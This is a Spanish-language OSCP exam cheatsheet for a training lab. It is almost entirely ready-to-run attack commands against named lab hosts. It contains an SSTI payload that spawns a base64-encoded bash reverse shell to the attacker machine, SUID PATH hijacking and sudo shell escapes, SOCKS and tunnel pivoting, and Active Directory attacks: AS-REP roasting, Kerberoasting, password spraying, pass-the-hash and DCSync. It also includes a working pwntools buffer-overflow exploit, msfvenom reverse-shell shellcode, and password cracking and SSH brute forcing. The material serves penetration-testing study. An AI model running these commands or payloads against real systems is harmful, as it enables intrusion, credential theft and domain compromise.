# Guía 08 · Cheatsheet OSCP

Objetivos: Kali `10.10.20.5` · web01 `10.10.20.10` · bof01 `10.10.20.20` · dc01 `172.16.50.10` · files01 `172.16.50.20` · dominio `CORP.LOCAL`.

---

## 🔎 Enumeración
```bash
nmap -sn 10.10.20.0/24
nmap -p- --min-rate=2000 -T4 <IP> ; nmap -p<abiertos> -sV -sC <IP>
feroxbuster -u http://<IP> -w /usr/share/wordlists/dirb/common.txt -x php,txt
whatweb http://<IP> ; nikto -h http://<IP>
```

## 🌐 SSTI (web01)
```bash
curl -sG http://10.10.20.10/card --data-urlencode 'name={{7*7}}'       # 49 = SSTI
curl -sG http://10.10.20.10/card --data-urlencode "name={{cycler.__init__.__globals__.os.popen('id').read()}}"
# reverse shell
CMD='bash -i >& /dev/tcp/10.10.20.5/4444 0>&1'; B64=$(echo -n "$CMD"|base64 -w0)
curl -sG http://10.10.20.10/card --data-urlencode "name={{cycler.__init__.__globals__.os.popen('echo $B64|base64 -d|bash').read()}}"
```

## ⬆️ PrivEsc Linux
```bash
sudo -l ; find / -perm -4000 -type f 2>/dev/null ; getcap -r / 2>/dev/null
cat /etc/crontab ; grep -rniE 'pass|secret' /opt /var/www 2>/dev/null
# web01: SUID 'backup' llama a tar por PATH relativo -> PATH hijack
printf '#!/bin/bash\n/bin/bash -p\n' > /tmp/tar; chmod +x /tmp/tar; PATH=/tmp:$PATH /usr/local/bin/backup
# files01: sudo tar
sudo tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh
# GTFOBins varios
sudo find . -exec /bin/sh \; -quit ; sudo python3 -c 'import os;os.system("/bin/bash")'
```

## 🔀 Pivoting
```bash
# chisel (SOCKS reverso)
chisel server -p 9000 --reverse &                     # Kali
/tmp/chisel client 10.10.20.5:9000 R:socks            # web01
proxychains4 nxc smb 172.16.50.10 -u svc_web -p 'Webpass123!'
# ligolo-ng
sudo ip tuntap add user root mode tun ligolo; sudo ip link set ligolo up
/opt/tools/ligolo-proxy -selfcert                     # Kali
/tmp/ligolo-agent -connect 10.10.20.5:11601 -ignore-cert   # web01
sudo ip route add 172.16.50.0/24 dev ligolo           # tras 'start' en la consola
# nmap por SOCKS
proxychains4 nmap -sT -Pn -p 22,80,88,389,445 172.16.50.10
```

## 🏛️ Active Directory
```bash
# Enumeración
nxc smb <DC> -u <u> -p <p> --users --groups --shares
nxc ldap <DC> -u <u> -p <p> --users
ldapsearch -x -H ldap://<DC> -D 'u@corp.local' -w '<p>' -b 'DC=corp,DC=local'
bloodhound-python -u <u> -p <p> -d corp.local -ns <DC> -c All
smbclient //<DC>/<share> -U 'corp.local\u%p' -c 'ls;get file'
# AS-REP roasting
impacket-GetNPUsers corp.local/ -dc-ip <DC> -no-pass -usersfile users.txt -format hashcat
hashcat -m 18200 asrep.hash rockyou.txt
# Kerberoasting
impacket-GetUserSPNs corp.local/<u>:<p> -dc-ip <DC> -request -outputfile kerb.hash
hashcat -m 13100 kerb.hash rockyou.txt
# Password spraying (1 pass -> N users)
nxc smb <DC> -u users.txt -p 'Password1' --continue-on-success
# Pass-the-Hash
nxc smb <IP> -u Administrator -H <NTLM>
impacket-psexec -hashes :<NTLM> Administrator@<IP>
evil-winrm -i <IP> -u <u> -H <NTLM>
# DCSync / dump del dominio (con Domain Admin)
impacket-secretsdump corp.local/<da>:<p>@<DC> -just-dc
```
> En este lab Samba: roasting/DCSync tienen límites de compatibilidad Kerberos → obtén las cuentas por **spraying** y prueba DA leyendo el share `[it-admin]`. Los comandos son los del examen real.

## 💥 Buffer Overflow (bof01)
```bash
# offset
python3 -c 'from pwn import *;print(cyclic(700).decode())'
python3 -c 'from pwn import *;context.arch="i386";print(cyclic_find(0x6661616c))'   # -> 544
# jmp esp
objdump -d /srv/bofserver | grep -B1 'ff e4'          # 0x08049253
# exploit (pwntools)
python3 - <<'PY'
from pwn import *; context.arch="i386"
p=b"A"*544+p32(0x08049253)+b"\x90"*16+asm(shellcraft.i386.linux.dupsh(4))
r=remote("10.10.20.20",9999); r.recv(); r.send(p); time.sleep(1); r.clean(1); r.interactive()
PY
# shellcode estilo examen
msfvenom -p linux/x86/shell_reverse_tcp LHOST=10.10.20.5 LPORT=4444 -b '\x00\x0a\x0d' -f py
```

## 🔑 Cracking
```bash
hashcat -m 18200 asrep.hash rockyou.txt      # AS-REP
hashcat -m 13100 kerb.hash  rockyou.txt      # Kerberoast (TGS)
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
hydra -L users.txt -P rockyou.txt ssh://<IP>
```

## 🐚 Reverse shells / estabilizar
```bash
bash -i >& /dev/tcp/10.10.20.5/4444 0>&1
python3 -c 'import pty;pty.spawn("/bin/bash")'   # Ctrl-Z; stty raw -echo; fg; export TERM=xterm
```

Mantén esta hoja abierta durante todo el laboratorio. **Try Harder.** 🔥
